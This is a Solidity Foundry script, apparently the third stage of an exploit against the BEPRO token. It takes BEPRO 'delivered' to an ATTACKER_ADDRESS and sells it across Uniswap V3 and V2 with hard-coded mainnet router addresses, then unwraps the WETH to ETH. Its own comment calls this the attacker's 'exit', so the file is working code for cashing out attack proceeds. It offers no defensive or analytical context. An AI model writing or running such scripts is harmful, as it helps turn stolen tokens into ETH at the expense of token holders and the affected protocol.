// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function startBroadcast() external;
    function stopBroadcast() external;
    function envUint(string calldata) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IUniswapV2Router {
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        returns (uint256[] memory amounts);
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
    function unwrapWETH9(uint256 amountMinimum, address recipient) external payable;
    function multicall(uint256 deadline, bytes[] calldata data) external payable returns (bytes[] memory results);
}

/// @notice Ethereum exit: sell all delivered BEPRO across Uniswap V3 (67.42%) + Uniswap V2 (32.58%),
/// unwrap WETH to ETH. Env: ATTACKER_ADDRESS, MIN_V3_WETH_OUT_WEI, MIN_V2_ETH_OUT_WEI, ETH_RPC_URL.
contract Step3_SellBepro {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant BEPRO_ETH = 0xCF3C8Be2e2C42331Da80EF210e9B1b307C03d36A;
    address constant V2_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant V3_ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;

    function run() external {
        address attacker = vm.envAddress("ATTACKER_ADDRESS");
        uint256 minV3Out = vm.envUint("MIN_V3_WETH_OUT_WEI");
        uint256 minV2Out = vm.envUint("MIN_V2_ETH_OUT_WEI");
        uint256 bal = IERC20(BEPRO_ETH).balanceOf(attacker);
        require(bal > 0, "no BEPRO delivered");
        uint256 v3Part = bal * 6742 / 10000;
        uint256 v2Part = bal - v3Part;
        uint256 deadline = block.timestamp + 900;

        vm.startBroadcast();
        IERC20(BEPRO_ETH).approve(V3_ROUTER, type(uint256).max);
        IERC20(BEPRO_ETH).approve(V2_ROUTER, v2Part);

        bytes[] memory calls = new bytes[](2);
        calls[0] = abi.encodeCall(
            ISwapRouter02.exactInputSingle,
            (
                ISwapRouter02.ExactInputSingleParams({
                    tokenIn: BEPRO_ETH,
                    tokenOut: WETH,
                    fee: 3000,
                    recipient: V3_ROUTER,
                    amountIn: v3Part,
                    amountOutMinimum: minV3Out,
                    sqrtPriceLimitX96: 0
                })
            )
        );
        calls[1] = abi.encodeCall(ISwapRouter02.unwrapWETH9, (minV3Out, attacker));
        ISwapRouter02(V3_ROUTER).multicall(deadline, calls);

        address[] memory path = new address[](2);
        path[0] = BEPRO_ETH;
        path[1] = WETH;
        IUniswapV2Router(V2_ROUTER).swapExactTokensForETH(v2Part, minV2Out, path, attacker, deadline);
        vm.stopBroadcast();
    }
}
